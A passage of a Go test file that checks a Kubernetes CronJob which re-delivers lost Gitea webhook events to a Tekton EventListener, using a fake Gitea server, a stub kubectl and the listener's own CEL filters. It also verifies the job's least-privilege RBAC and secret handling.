package adharplatform

import (
	"bufio"
	"crypto/hmac"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"cel.dev/cel-go/cel"
	"gopkg.in/yaml.v3"
)

// A push or a preview pull request that never became an app-ci run is built
// anyway.
//
// app-ci starts from ONE Gitea delivery per event: Gitea does not retry, and
// el-app-ci answers 202 before it runs its triggers, so a delivery that dies
// at the interceptor is recorded as a success. On GCP (2026-12-04) three of
// four scaffolded Applications were never built that way, and nothing noticed.
// application/adhar-supply-chain/manifests/76-app-ci-catchup.yaml re-delivers
// such an event through the listener; these tests drive its script against a
// fake Gitea, a fake listener and a stub kubectl, evaluate the listener's own
// CEL filters on what it sends, and pin the manifest.

const (
	catchupManifest = "application/adhar-supply-chain/manifests/76-app-ci-catchup.yaml"
	appCIManifest   = "application/adhar-supply-chain/manifests/70-app-ci.yaml"
	libTriggers     = "application/adhar-libraries/manifests/triggers.yaml"
	catchupLedger   = "app-ci-catchup-ledger"
	catchupUser     = "gitea_admin"
	catchupPass     = "not-a-real-password"
	catchupNow      = "2026-12-04T19:30:00Z"
)

var catchupNowT, _ = time.Parse(time.RFC3339, catchupNow)

func catchupDocs(t *testing.T) []k8sDoc { t.Helper(); return docsOf(t, catchupManifest) }

func catchupConfigMap(t *testing.T) k8sDoc {
	t.Helper()
	var found []k8sDoc
	for _, d := range catchupDocs(t) {
		if d["kind"] == "ConfigMap" {
			found = append(found, d)
		}
	}
	if len(found) != 1 {
		t.Fatalf("%s: want exactly one ConfigMap (the script), found %d", catchupManifest, len(found))
	}
	return found[0]
}

func catchupScript(t *testing.T) string {
	t.Helper()
	s, _ := sgDig(catchupConfigMap(t), "data", "catchup.py").(string)
	if s == "" {
		t.Fatal("the catch-up ConfigMap carries no catchup.py")
	}
	// docsOf splits on "\n---", which takes the block scalar's final newline
	// with it; the API server stores the script with it.
	if !strings.HasSuffix(s, "\n") {
		s += "\n"
	}
	return s
}

// num reads a YAML number whichever Go type the decoder chose.
func num(v any) (float64, bool) {
	switch n := v.(type) {
	case int:
		return float64(n), true
	case int64:
		return float64(n), true
	case float64:
		return n, true
	}
	return 0, false
}

// ── the listener's filters, evaluated ──────────────────────────────────────

// listenerFilter is the CEL filter of trigger `trigger` on EventListener `el`.
func listenerFilter(t *testing.T, file, el, trigger string) string {
	t.Helper()
	for _, raw := range sgDig(findDoc(t, docsOf(t, file), "EventListener", el), "spec", "triggers").([]any) {
		tr := raw.(map[string]any)
		if tr["name"] == trigger {
			return fmt.Sprint(sgDig(tr, "interceptors", 0, "params", 0, "value"))
		}
	}
	t.Fatalf("EventListener %s has no trigger %s", el, trigger)
	return ""
}

func triggerBinding(t *testing.T, file, el, trigger string) k8sDoc {
	t.Helper()
	for _, raw := range sgDig(findDoc(t, docsOf(t, file), "EventListener", el), "spec", "triggers").([]any) {
		tr := raw.(map[string]any)
		if tr["name"] != trigger {
			continue
		}
		name := fmt.Sprint(sgDig(tr, "bindings", 0, "ref"))
		for _, d := range docsOf(t, file) {
			if d["kind"] == "TriggerBinding" && sgDig(d, "metadata", "name") == name {
				return d
			}
		}
		t.Fatalf("trigger %s/%s names TriggerBinding %s, which %s does not ship", el, trigger, name, file)
	}
	t.Fatalf("EventListener %s has no trigger %s", el, trigger)
	return nil
}

// celAccepts evaluates a Tekton CEL interceptor filter the way the interceptor
// does: true continues the trigger; false, or any evaluation error (a missing
// field, a method on the wrong type), refuses it.
func celAccepts(t *testing.T, filter string, body map[string]any) bool {
	t.Helper()
	env, err := cel.NewEnv(cel.Variable("body", cel.MapType(cel.StringType, cel.DynType)))
	if err != nil {
		t.Fatal(err)
	}
	ast, iss := env.Compile(filter)
	if iss != nil && iss.Err() != nil {
		t.Fatalf("the filter does not compile: %v\n%s", iss.Err(), filter)
	}
	prg, err := env.Program(ast)
	if err != nil {
		t.Fatal(err)
	}
	out, _, err := prg.Eval(map[string]any{"body": body})
	if err != nil {
		return false
	}
	ok, _ := out.Value().(bool)
	return ok
}

// ── the world the script sees ──────────────────────────────────────────────

type catchupPR struct {
	number         int
	sha, ref, base string
	labels         []string
	updated        time.Duration // ago
}

type catchupRepo struct {
	org, name, sha, message string
	committed, updated      time.Duration // ago
	empty, noMain           bool
	parents                 []string
	prs                     []catchupPR
}

type catchupHook struct {
	url      string // "" = the listener
	active   bool
	events   []string
	branches string
}

type catchupWorld struct {
	orgs  []string
	hooks map[string][]catchupHook
	repos []catchupRepo
	runs  []obj
	// The organisations with a tenant app-ci Trigger on the cluster.
	tenants []string
	// Those of them whose pull requests it builds too.
	previewing []string
}

func appHook() catchupHook {
	return catchupHook{active: true, events: []string{"push", "pull_request"}}
}

// lost is a HEAD pushed ago and committed just before, in org adhar.
func lost(name string, ago time.Duration) catchupRepo {
	return catchupRepo{org: "adhar", name: name, sha: shaOf(name), message: "feat: " + name,
		committed: ago + 10*time.Second, updated: ago, parents: []string{shaOf(name + "^")}}
}

// built is a repository whose main HEAD is app-ci's own writeback, so only its
// pull requests are in play.
func built(name string, prs ...catchupPR) catchupRepo {
	r := lost(name, 2*time.Hour)
	r.message = "ci: deploy abc [skip ci]"
	r.prs = prs
	return r
}

// previewPR is an open PR labelled preview, last updated ago.
func previewPR(n int, branch string, ago time.Duration) catchupPR {
	return catchupPR{number: n, sha: shaOf(fmt.Sprintf("pr-%d-%s", n, branch)), ref: branch, base: "main",
		labels: []string{"enhancement", "preview"}, updated: ago}
}

func shaOf(s string) string {
	h := sha256.Sum256([]byte(s))
	return hex.EncodeToString(h[:20])
}

func appCIRun(repo, revision, reason string, labels map[string]string) obj {
	l := obj{"tekton.dev/pipeline": "app-ci", "adhar.io/app": repo}
	for k, v := range labels {
		l[k] = v
	}
	status := obj{"conditions": []obj{{"type": "Succeeded", "status": map[string]string{
		"Succeeded": "True", "Failed": "False", "Running": "Unknown"}[reason], "reason": reason}}}
	return obj{
		"metadata": obj{"name": "app-ci-" + repo + "-x", "namespace": "adhar-system", "labels": l},
		"spec": obj{"params": []obj{
			{"name": "repo-name", "value": repo}, {"name": "revision", "value": revision}}},
		"status": status,
	}
}

func previewRun(repo, revision, reason string) obj {
	return appCIRun(repo, revision, reason, map[string]string{"adhar.io/preview": "true"})
}

func defaultCatchupWorld(repos ...catchupRepo) *catchupWorld {
	return &catchupWorld{
		orgs:  []string{"adhar"},
		hooks: map[string][]catchupHook{"adhar": {appHook()}},
		repos: repos,
	}
}

type catchupPost struct {
	Header http.Header
	Body   []byte
}

func (p catchupPost) payload(t *testing.T) obj {
	t.Helper()
	var m obj
	if err := json.Unmarshal(p.Body, &m); err != nil {
		t.Fatalf("the re-fire is not JSON: %v\n%s", err, p.Body)
	}
	return m
}

// sha is the commit a re-fire builds: `after` for a push, the PR head's sha.
func (p catchupPost) sha(t *testing.T) string {
	pl := p.payload(t)
	if v, ok := pl["after"]; ok {
		return fmt.Sprint(v)
	}
	return fmt.Sprint(sgDig(pl, "pull_request", "head", "sha"))
}

// catchupFakeGitea serves the Gitea API the script reads, as Gitea pages it:
// never more than two items a page, whatever `limit` asks for.
func catchupFakeGitea(t *testing.T, w *catchupWorld, now time.Time, listener string) *httptest.Server {
	t.Helper()
	wantAuth := "Basic " + base64.StdEncoding.EncodeToString([]byte(catchupUser+":"+catchupPass))
	ts := func(ago time.Duration) string { return now.Add(-ago).UTC().Format(time.RFC3339) }
	page := func(r *http.Request, items []obj) []obj {
		p, _ := strconv.Atoi(r.URL.Query().Get("page"))
		if p < 1 {
			p = 1
		}
		lim := 2
		start := (p - 1) * lim
		if start >= len(items) {
			return []obj{}
		}
		end := start + lim
		if end > len(items) {
			end = len(items)
		}
		return items[start:end]
	}
	srv := httptest.NewServer(http.HandlerFunc(func(rw http.ResponseWriter, r *http.Request) {
		if r.Header.Get("Authorization") != wantAuth {
			http.Error(rw, "unauthorized", http.StatusUnauthorized)
			return
		}
		parts := strings.Split(strings.TrimPrefix(r.URL.Path, "/api/v1/"), "/")
		reply := func(v any) { _ = json.NewEncoder(rw).Encode(v) }
		repoOf := func(org, name string) *catchupRepo {
			for i := range w.repos {
				if w.repos[i].org == org && w.repos[i].name == name {
					return &w.repos[i]
				}
			}
			return nil
		}
		switch {
		case len(parts) == 2 && parts[0] == "admin" && parts[1] == "orgs":
			var items []obj
			for _, o := range w.orgs {
				items = append(items, obj{"username": o})
			}
			reply(page(r, items))
		case len(parts) == 3 && parts[0] == "orgs" && parts[2] == "hooks":
			var items []obj
			for i, h := range w.hooks[parts[1]] {
				url := h.url
				if url == "" {
					url = listener
				}
				items = append(items, obj{"id": i + 1, "type": "gitea", "active": h.active, "events": h.events,
					"branch_filter": h.branches, "config": obj{"url": url, "content_type": "json"}})
			}
			reply(page(r, items))
		case len(parts) == 3 && parts[0] == "orgs" && parts[2] == "repos":
			var items []obj
			for _, rp := range w.repos {
				if rp.org == parts[1] {
					items = append(items, obj{"name": rp.name, "full_name": rp.org + "/" + rp.name,
						"empty": rp.empty, "default_branch": "main", "updated_at": ts(rp.updated),
						"open_pr_counter": len(rp.prs)})
				}
			}
			reply(page(r, items))
		case len(parts) == 5 && parts[0] == "repos" && parts[3] == "branches":
			if rp := repoOf(parts[1], parts[2]); rp != nil && parts[4] == "main" && !rp.noMain && !rp.empty {
				reply(obj{"name": "main", "commit": obj{"id": rp.sha, "message": rp.message, "timestamp": ts(rp.committed)}})
				return
			}
			http.NotFound(rw, r)
		case len(parts) == 4 && parts[0] == "repos" && parts[3] == "pulls":
			rp := repoOf(parts[1], parts[2])
			if rp == nil {
				http.NotFound(rw, r)
				return
			}
			if r.URL.Query().Get("state") != "open" || r.URL.Query().Get("sort") != "recentupdate" {
				t.Errorf("pulls listed with %s; the script walks OPEN PRs, newest update first", r.URL.RawQuery)
			}
			prs := append([]catchupPR{}, rp.prs...)
			sort.Slice(prs, func(i, j int) bool { return prs[i].updated < prs[j].updated })
			var items []obj
			for _, pr := range prs {
				var labels []obj
				for _, l := range pr.labels {
					labels = append(labels, obj{"id": len(l), "name": l, "color": "ffffff"})
				}
				items = append(items, obj{"number": pr.number, "state": "open", "updated_at": ts(pr.updated),
					"labels": labels, "head": obj{"ref": pr.ref, "sha": pr.sha, "label": pr.ref},
					"base": obj{"ref": pr.base, "sha": rp.sha}})
			}
			reply(page(r, items))
		case len(parts) == 6 && parts[0] == "repos" && parts[3] == "git" && parts[4] == "commits":
			if rp := repoOf(parts[1], parts[2]); rp != nil && rp.sha == parts[5] {
				var ps []obj
				for _, p := range rp.parents {
					ps = append(ps, obj{"sha": p})
				}
				reply(obj{"sha": rp.sha, "parents": ps})
				return
			}
			http.NotFound(rw, r)
		default:
			t.Errorf("unexpected Gitea call %s %s", r.Method, r.URL)
			http.NotFound(rw, r)
		}
	}))
	t.Cleanup(srv.Close)
	return srv
}

type catchupListener struct {
	srv   *httptest.Server
	mu    sync.Mutex
	posts []catchupPost
}

func newCatchupListener(t *testing.T) *catchupListener {
	t.Helper()
	l := &catchupListener{}
	l.srv = httptest.NewServer(http.HandlerFunc(func(rw http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		if r.Method != http.MethodPost || r.URL.Path != "/" {
			t.Errorf("listener got %s %s", r.Method, r.URL)
		}
		l.mu.Lock()
		l.posts = append(l.posts, catchupPost{Header: r.Header.Clone(), Body: b})
		n := len(l.posts)
		l.mu.Unlock()
		rw.Header().Set("Content-Type", "application/json")
		rw.WriteHeader(http.StatusAccepted)
		fmt.Fprintf(rw, `{"eventListener":"app-ci","namespace":"adhar-system","eventID":"ev-%d"}`, n)
	}))
	t.Cleanup(l.srv.Close)
	return l
}

func (l *catchupListener) take() []catchupPost {
	l.mu.Lock()
	defer l.mu.Unlock()
	out := l.posts
	l.posts = nil
	return out
}

// catchupStubKubectl serves app-ci PipelineRuns (filtered by the label
// selector as the API server would) and the ledger ConfigMap, which it keeps
// between runs like the API server, resourceVersion included. Anything else
// is refused.
const catchupStubKubectl = `import json, os, sys
d = os.environ["FIXTURES"]
args = sys.argv[1:]
stdin = sys.stdin.read() if "-f" in args else ""
with open(os.path.join(d, "calls.jsonl"), "a") as f:
    f.write(json.dumps({"args": args, "stdin": stdin}) + "\n")
# As kubectl does in a pod: a client-config flag replaces the service-account
# fallback with a configuration whose server is localhost:8080 (see
# TestNoInClusterKubectlCallDisablesTheServiceAccountFallback).
for a in args:
    if a.split("=", 1)[0] in ("--request-timeout", "--insecure-skip-tls-verify", "--tls-server-name",
                              "--certificate-authority", "--client-certificate", "--client-key", "--token"):
        sys.stderr.write("The connection to the server localhost:8080 was refused - did you specify the right host or port?\n")
        sys.exit(1)
while args and args[0].startswith("-"):
    args = args[2:] if args[0] in ("-n", "--namespace") else args[1:]
fail = os.environ.get("STUB_FAIL", "")
if fail and " ".join(args).startswith(fail):
    sys.stderr.write("Error from server (Forbidden): refused\n")
    sys.exit(1)
def unexpected():
    sys.stderr.write("unexpected kubectl call: %r\n" % (args,))
    sys.exit(2)
cm_path = os.path.join(d, "ledger-cm.json")
def selected(labels, selector):
    for term in selector.split(","):
        if "!=" in term:
            k, v = term.split("!=", 1)
            if labels.get(k) == v:
                return False
        else:
            k, v = term.split("=", 1)
            if labels.get(k) != v:
                return False
    return True
if args[:2] == ["get", "pipelineruns"]:
    if "-l" not in args or args[-2:] != ["-o", "json"]:
        unexpected()
    sel = args[args.index("-l") + 1]
    items = json.load(open(os.path.join(d, "runs.json")))
    items = [r for r in items if selected(r["metadata"].get("labels") or {}, sel)]
    sys.stdout.write(json.dumps({"kind": "List", "items": items}))
elif args == ["get", "triggers.triggers.tekton.dev", "-l", "adhar.io/app-ci=tenant", "-o", "json"]:
    sys.stdout.write(open(os.path.join(d, "triggers.json")).read())
elif args[:3] == ["get", "configmap", "app-ci-catchup-ledger"]:
    if not os.path.exists(cm_path):
        sys.stderr.write('Error from server (NotFound): configmaps "app-ci-catchup-ledger" not found\n')
        sys.exit(1)
    sys.stdout.write(open(cm_path).read())
elif args[0] in ("create", "replace") and args[1:3] == ["-f", "-"]:
    cm = json.loads(stdin)
    if cm.get("kind") != "ConfigMap" or cm["metadata"]["name"] != "app-ci-catchup-ledger":
        unexpected()
    exists = os.path.exists(cm_path)
    if args[0] == "create" and exists:
        sys.stderr.write("Error from server (AlreadyExists)\n"); sys.exit(1)
    rv = 0
    if args[0] == "replace":
        if not exists:
            sys.stderr.write("Error from server (NotFound)\n"); sys.exit(1)
        rv = int(json.load(open(cm_path))["metadata"]["resourceVersion"])
        if cm["metadata"].get("resourceVersion") != str(rv):
            sys.stderr.write("Error from server (Conflict)\n"); sys.exit(1)
    cm["metadata"]["resourceVersion"] = str(rv + 1)
    json.dump(cm, open(cm_path, "w"))
    if args[3:5] == ["-o", "jsonpath={.metadata.resourceVersion}"]:
        sys.stdout.write(str(rv + 1))
else:
    unexpected()
`

type catchupRun struct {
	posts []catchupPost
	calls []relCall
	out   string
	ok    bool
}

// catchupEnv is one persistent cluster: the ledger survives between runs.
type catchupEnv struct {
	t        *testing.T
	dir      string
	world    *catchupWorld
	listener *catchupListener
}

func newCatchupEnv(t *testing.T, w *catchupWorld) *catchupEnv {
	t.Helper()
	py := relPython(t)
	dir := t.TempDir()
	bin := filepath.Join(dir, "bin")
	if err := os.MkdirAll(bin, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(bin, "kubectl"), []byte("#!"+py+" -IS\n"+catchupStubKubectl), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "catchup.py"), []byte(catchupScript(t)), 0o644); err != nil {
		t.Fatal(err)
	}
	return &catchupEnv{t: t, dir: dir, world: w, listener: newCatchupListener(t)}
}

// run runs the shipped script once, `later` after catchupNow. Every re-fire
// it makes must pass the listener's REAL filter for its event: a re-fire the
// listener would refuse is no catch-up at all.
func (e *catchupEnv) run(later time.Duration, env ...string) catchupRun {
	t := e.t
	t.Helper()
	now := catchupNowT.Add(later)
	runs := e.world.runs
	if runs == nil {
		runs = []obj{}
	}
	b, _ := json.Marshal(runs)
	if err := os.WriteFile(filepath.Join(e.dir, "runs.json"), b, 0o644); err != nil {
		t.Fatal(err)
	}
	triggers := []obj{}
	for _, o := range e.world.tenants {
		triggers = append(triggers, obj{"metadata": obj{"name": "app-push-" + o,
			"labels": obj{"adhar.io/app-ci": "tenant", "adhar.io/organisation": o}}})
	}
	for _, o := range e.world.previewing {
		triggers = append(triggers, obj{"metadata": obj{"name": "app-pr-" + o,
			"labels": obj{"adhar.io/app-ci": "tenant", "adhar.io/app-ci-previews": "true", "adhar.io/organisation": o}}})
	}
	b, _ = json.Marshal(obj{"kind": "List", "items": triggers})
	if err := os.WriteFile(filepath.Join(e.dir, "triggers.json"), b, 0o644); err != nil {
		t.Fatal(err)
	}
	_ = os.Remove(filepath.Join(e.dir, "calls.jsonl"))
	listener := e.listener.srv.URL
	gitea := catchupFakeGitea(t, e.world, catchupNowT, listener)
	cmd := exec.Command(relPython(t), "-I", "-S", filepath.Join(e.dir, "catchup.py"))
	cmd.Env = append([]string{
		"PATH=" + filepath.Join(e.dir, "bin") + string(os.PathListSeparator) + os.Getenv("PATH"),
		"FIXTURES=" + e.dir, "NOW=" + now.Format(time.RFC3339),
		"GITEA_API=" + gitea.URL + "/api/v1", "LISTENER_URL=" + listener,
		"GITEA_USER=" + catchupUser, "GITEA_PASSWORD=" + catchupPass,
	}, append(catchupCronJobTunables(t), env...)...)
	out, err := cmd.CombinedOutput()
	gitea.Close()
	r := catchupRun{posts: e.listener.take(), out: string(out), ok: err == nil}
	if err != nil {
		if _, isExit := err.(*exec.ExitError); !isExit {
			t.Fatalf("catch-up did not run: %v\n%s", err, out)
		}
	}
	if strings.Contains(string(out), "Traceback") {
		t.Fatalf("catch-up crashed:\n%s", out)
	}
	filters := map[string]string{
		"push":         listenerFilter(t, appCIManifest, "app-ci", "app-push"),
		"pull_request": listenerFilter(t, appCIManifest, "app-ci", "pr-preview-build"),
	}
	for _, p := range r.posts {
		ev := p.Header.Get("X-Gitea-Event")
		f, ok := filters[ev]
		if !ok {
			t.Errorf("a re-fire carries X-Gitea-Event %q; app-ci builds push and pull_request", ev)
			continue
		}
		accepted := celAccepts(t, f, p.payload(t))
		for _, o := range e.world.tenants {
			accepted = accepted || ev == "push" && celAccepts(t, tenantPushFilter(t, o), p.payload(t))
		}
		for _, o := range e.world.previewing {
			accepted = accepted || ev == "pull_request" && celAccepts(t, tenantPRFilter(t, o), p.payload(t))
		}
		if !accepted {
			t.Errorf("the listener's %s filter REFUSES this re-fire:\n%s", ev, p.Body)
		}
	}
	if f, err := os.Open(filepath.Join(e.dir, "calls.jsonl")); err == nil {
		s := bufio.NewScanner(f)
		s.Buffer(make([]byte, 1<<20), 1<<20)
		for s.Scan() {
			var c relCall
			if err := json.Unmarshal(s.Bytes(), &c); err != nil {
				t.Fatal(err)
			}
			r.calls = append(r.calls, c)
		}
		f.Close()
	}
	return r
}

func (e *catchupEnv) ledger() map[string]obj {
	e.t.Helper()
	b, err := os.ReadFile(filepath.Join(e.dir, "ledger-cm.json"))
	if os.IsNotExist(err) {
		return nil
	} else if err != nil {
		e.t.Fatal(err)
	}
	var cm obj
	if err := json.Unmarshal(b, &cm); err != nil {
		e.t.Fatal(err)
	}
	var l map[string]obj
	if err := json.Unmarshal([]byte(fmt.Sprint(sgDig(cm, "data", "ledger.json"))), &l); err != nil {
		e.t.Fatal(err)
	}
	return l
}

// catchupCronJobTunables are the CronJob's own settings, so the tests run the
// script as it is deployed.
func catchupCronJobTunables(t *testing.T) []string {
	t.Helper()
	var out []string
	for _, e := range catchupContainerEnv(t) {
		name, _ := e["name"].(string)
		v, literal := e["value"].(string)
		if literal && (strings.HasSuffix(name, "_SECONDS") || name == "MAX_PER_RUN" || name == "MAX_ATTEMPTS") {
			out = append(out, name+"="+v)
		}
	}
	if len(out) != 5 {
		t.Fatalf("the CronJob should set MIN_AGE_SECONDS, MAX_AGE_SECONDS, MAX_PER_RUN, RETRY_AFTER_SECONDS and MAX_ATTEMPTS, got %v", out)
	}
	return out
}

func catchupCronJob(t *testing.T) k8sDoc {
	t.Helper()
	return findDoc(t, catchupDocs(t), "CronJob", "app-ci-catchup")
}

func catchupPod(t *testing.T) map[string]any {
	t.Helper()
	p, _ := sgDig(catchupCronJob(t), "spec", "jobTemplate", "spec", "template", "spec").(map[string]any)
	if p == nil {
		t.Fatal("CronJob app-ci-catchup has no pod spec")
	}
	return p
}

func catchupContainerEnv(t *testing.T) []map[string]any {
	t.Helper()
	var out []map[string]any
	for _, e := range sgDig(catchupPod(t), "containers", 0, "env").([]any) {
		out = append(out, e.(map[string]any))
	}
	return out
}

func catchupEnvValue(t *testing.T, name string) string {
	t.Helper()
	for _, e := range catchupContainerEnv(t) {
		if e["name"] == name {
			return fmt.Sprint(e["value"])
		}
	}
	t.Fatalf("the catch-up container sets no %s", name)
	return ""
}

func shas(t *testing.T, posts []catchupPost) []string {
	t.Helper()
	var out []string
	for _, p := range posts {
		out = append(out, p.sha(t))
	}
	return out
}

func wantFiredSHAs(t *testing.T, r catchupRun, want ...string) {
	t.Helper()
	got := shas(t, r.posts)
	if strings.Join(got, ",") != strings.Join(want, ",") {
		t.Fatalf("re-fired %v, want %v\noutput:\n%s", got, want, r.out)
	}
}

func wantFired(t *testing.T, r catchupRun, want ...catchupRepo) {
	t.Helper()
	var w []string
	for _, rp := range want {
		w = append(w, rp.sha)
	}
	wantFiredSHAs(t, r, w...)
}

// ── the manifest ───────────────────────────────────────────────────────────

func TestAppCICatchupIsACronJobWithLeastPrivilege(t *testing.T) {
	cj := catchupCronJob(t)
	if sgDig(cj, "spec", "concurrencyPolicy") != "Forbid" {
		t.Error("two catch-ups at once would both re-fire the same event: concurrencyPolicy must be Forbid")
	}
	// Every two minutes: with the 3-minute age bound a lost build starts 3-5
	// minutes after its push. The deadline below is sized for it.
	if s := sgDig(cj, "spec", "schedule"); s != "*/2 * * * *" {
		t.Errorf("schedule %v; the deadline below is sized for every two minutes", s)
	}
	deadline, _ := num(sgDig(cj, "spec", "jobTemplate", "spec", "activeDeadlineSeconds"))
	if deadline <= 0 || deadline >= 120 {
		t.Errorf("activeDeadlineSeconds %v: under Forbid a hung run must end before the next tick", deadline)
	}
	pod := catchupPod(t)
	if pod["serviceAccountName"] != "app-ci-catchup" {
		t.Errorf("runs as %v; it must have its own identity", pod["serviceAccountName"])
	}
	c := sgDig(pod, "containers", 0).(map[string]any)
	if img := fmt.Sprint(c["image"]); img != "docker.io/alpine/k8s:1.37.4" {
		t.Errorf("image %s: use the pinned alpine/k8s the platform's other kubectl+python jobs use", img)
	}
	if fmt.Sprint(c["command"]) != "[python3 -I /scripts/catchup.py]" {
		t.Errorf("command %v", c["command"])
	}
	if sgDig(c, "securityContext", "readOnlyRootFilesystem") != true || sgDig(pod, "securityContext", "runAsNonRoot") != true {
		t.Error("the catch-up must run non-root on a read-only root filesystem")
	}
	if sgDig(pod, "volumes", 0, "configMap", "name") != sgDig(catchupConfigMap(t), "metadata", "name") {
		t.Errorf("the CronJob mounts %v, not the script ConfigMap %v",
			sgDig(pod, "volumes", 0, "configMap", "name"), sgDig(catchupConfigMap(t), "metadata", "name"))
	}
	// el-app-ci-ingress admits the catch-up by this label.
	if sgDig(catchupCronJob(t), "spec", "jobTemplate", "spec", "template", "metadata", "labels", "app.kubernetes.io/name") != "app-ci-catchup" {
		t.Error("the catch-up's pods must carry app.kubernetes.io/name: app-ci-catchup, the label el-app-ci-ingress admits")
	}
	for _, e := range catchupContainerEnv(t) {
		if e["name"] == "GITEA_USER" || e["name"] == "GITEA_PASSWORD" {
			if sgDig(e, "valueFrom", "secretKeyRef", "name") != "gitea-credential" {
				t.Errorf("%s must come from Secret gitea-credential, injected by the kubelet", e["name"])
			}
		}
	}

	// RBAC: list app-ci runs; create, read and update its own ledger. No
	// Secrets, no PipelineRun writes, nothing cluster-scoped.
	type rule struct{ group, resource, verbs, names string }
	var got []string
	for _, d := range catchupDocs(t) {
		switch d["kind"] {
		case "ClusterRole", "ClusterRoleBinding":
			t.Errorf("%s/%v: the catch-up needs nothing cluster-scoped", d["kind"], sgDig(d, "metadata", "name"))
		case "Role":
			for _, raw := range d["rules"].([]any) {
				r := raw.(map[string]any)
				join := func(k string) string {
					var s []string
					for _, v := range toSlice(r[k]) {
						s = append(s, fmt.Sprint(v))
					}
					sort.Strings(s)
					return strings.Join(s, ",")
				}
				got = append(got, fmt.Sprint(rule{join("apiGroups"), join("resources"), join("verbs"), join("resourceNames")}))
			}
		case "RoleBinding":
			if sgDig(d, "roleRef", "name") != "app-ci-catchup" || sgDig(d, "subjects", 0, "name") != "app-ci-catchup" {
				t.Errorf("RoleBinding %v must bind Role app-ci-catchup to ServiceAccount app-ci-catchup", sgDig(d, "metadata", "name"))
			}
		}
	}
	sort.Strings(got)
	want := []string{
		fmt.Sprint(rule{"", "configmaps", "create", ""}),
		fmt.Sprint(rule{"", "configmaps", "get,update", catchupLedger}),
		fmt.Sprint(rule{"tekton.dev", "pipelineruns", "list", ""}),
		fmt.Sprint(rule{"triggers.tekton.dev", "triggers", "list", ""}),
	}
	sort.Strings(want)
	if strings.Join(got, "\n") != strings.Join(want, "\n") {
		t.Errorf("Role app-ci-catchup grants\n  %s\nwant exactly\n  %s", strings.Join(got, "\n  "), strings.Join(want, "\n  "))
	}
	if !strings.Contains(catchupScript(t), `"LEDGER_CONFIGMAP", "`+catchupLedger+`"`) {
		t.Errorf("the script's ledger is not ConfigMap/%s, the one name the Role lets it read and write", catchupLedger)
	}
}

// The script lives in a ConfigMap named by its content, so changing it changes
// the CronJob as well.
func TestAppCICatchupScriptIsNamedByItsHash(t *testing.T) {
	sum := sha256.Sum256([]byte(catchupScript(t)))
	want := "app-ci-catchup-" + hex.EncodeToString(sum[:])[:8]
	if got := sgDig(catchupConfigMap(t), "metadata", "name"); got != want {
		t.Errorf("the script ConfigMap is %v; its content hashes to %s — rename it (and the CronJob's volume) to that", got, want)
	}
}

// The catch-up selects the organisations whose hooks deliver to app-ci by the
// listener's address, so it must be the address those hooks are registered
// with — by the supply-chain package on `adhar` and by every Repository.
func TestAppCICatchupWatchesTheListenerTheHooksDeliverTo(t *testing.T) {
	url := catchupEnvValue(t, "LISTENER_URL")
	reg := readStackFile(t, appCIManifest)
	if !strings.Contains(reg, "EL="+url+"\n") {
		t.Errorf("register-app-ci-webhook does not register %s", url)
	}
	comp, err := os.ReadFile(filepath.Join(stackRoot(t), "..", "controlplane", "configuration", "compositions", "repository", "local.yaml"))
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(comp), `$ciListener := "`+url+`"`) {
		t.Errorf("the Repository composition registers its app-ci hook somewhere other than %s", url)
	}
}

// ── what a re-fire is ──────────────────────────────────────────────────────

func TestAppCICatchupRefiresOnlyThroughTheEventListener(t *testing.T) {
	nodeFunc := lost("node-func", 20*time.Minute)
	e := newCatchupEnv(t, defaultCatchupWorld(nodeFunc))
	r := e.run(0)
	if !r.ok {
		t.Fatalf("run failed:\n%s", r.out)
	}
	wantFired(t, r, nodeFunc)
	p := r.posts[0]
	for k, v := range map[string]string{"X-Gitea-Event": "push", "X-Gitea-Event-Type": "push", "Content-Type": "application/json"} {
		if p.Header.Get(k) != v {
			t.Errorf("header %s = %q, want %q (a Gitea push delivery)", k, p.Header.Get(k), v)
		}
	}
	if p.Header.Get("X-Gitea-Delivery") == "" {
		t.Error("no X-Gitea-Delivery")
	}
	// No secret on the hook: Gitea sends an empty signature, and so does this.
	if v, ok := p.Header["X-Gitea-Signature"]; !ok || v[0] != "" {
		t.Errorf("X-Gitea-Signature %v, want present and empty when no secret is configured", v)
	}
	if want := "re-fired app-ci push for adhar/node-func@" + nodeFunc.sha; !strings.Contains(r.out, want) {
		t.Errorf("the re-fire is not logged as %q:\n%s", want, r.out)
	}
	// Never a PipelineRun of its own: the only writes are its ledger.
	for _, c := range r.calls {
		verb := kubectlVerb(c.Args)
		if verb == "get" {
			continue
		}
		if (verb != "create" && verb != "replace") || !strings.Contains(c.Stdin, `"name": "`+catchupLedger+`"`) {
			t.Errorf("kubectl %v: the catch-up writes nothing but its ledger; a build is started by the listener", c.Args)
		}
	}
	if regexp.MustCompile(`(?i)kind"?\s*[:=]\s*"?PipelineRun`).MatchString(catchupScript(t)) {
		t.Error("the script composes a PipelineRun: re-fires must go through the EventListener so its filter and TriggerTemplate apply")
	}

	// Signed with the hook's secret when there is one, as Gitea signs.
	e2 := newCatchupEnv(t, defaultCatchupWorld(nodeFunc))
	r2 := e2.run(0, "WEBHOOK_SECRET=s3cret")
	if len(r2.posts) != 1 {
		t.Fatalf("want one re-fire, got %d:\n%s", len(r2.posts), r2.out)
	}
	mac := hmac.New(sha256.New, []byte("s3cret"))
	mac.Write(r2.posts[0].Body)
	if got, want := r2.posts[0].Header.Get("X-Gitea-Signature"), hex.EncodeToString(mac.Sum(nil)); got != want {
		t.Errorf("X-Gitea-Signature %q, want HMAC-SHA256 of the body %q", got, want)
	}
	if strings.Contains(r2.out, "s3cret") || strings.Contains(r2.out, catchupPass) {
		t.Error("the catch-up printed a secret")
	}
}

// bodyPathRe matches a `body.<path>` the listener reads, from a CEL expression
// or a TriggerBinding's $(body.<path>).
var bodyPathRe = regexp.MustCompile(`body\.([a-z_]+(?:\.[a-z_]+)*)(\()?`)

// bodyPaths drops a trailing CEL method (`message.contains(` reads `message`).
func bodyPaths(expr string) []string {
	var out []string
	for _, m := range bodyPathRe.FindAllStringSubmatch(expr, -1) {
		p := m[1]
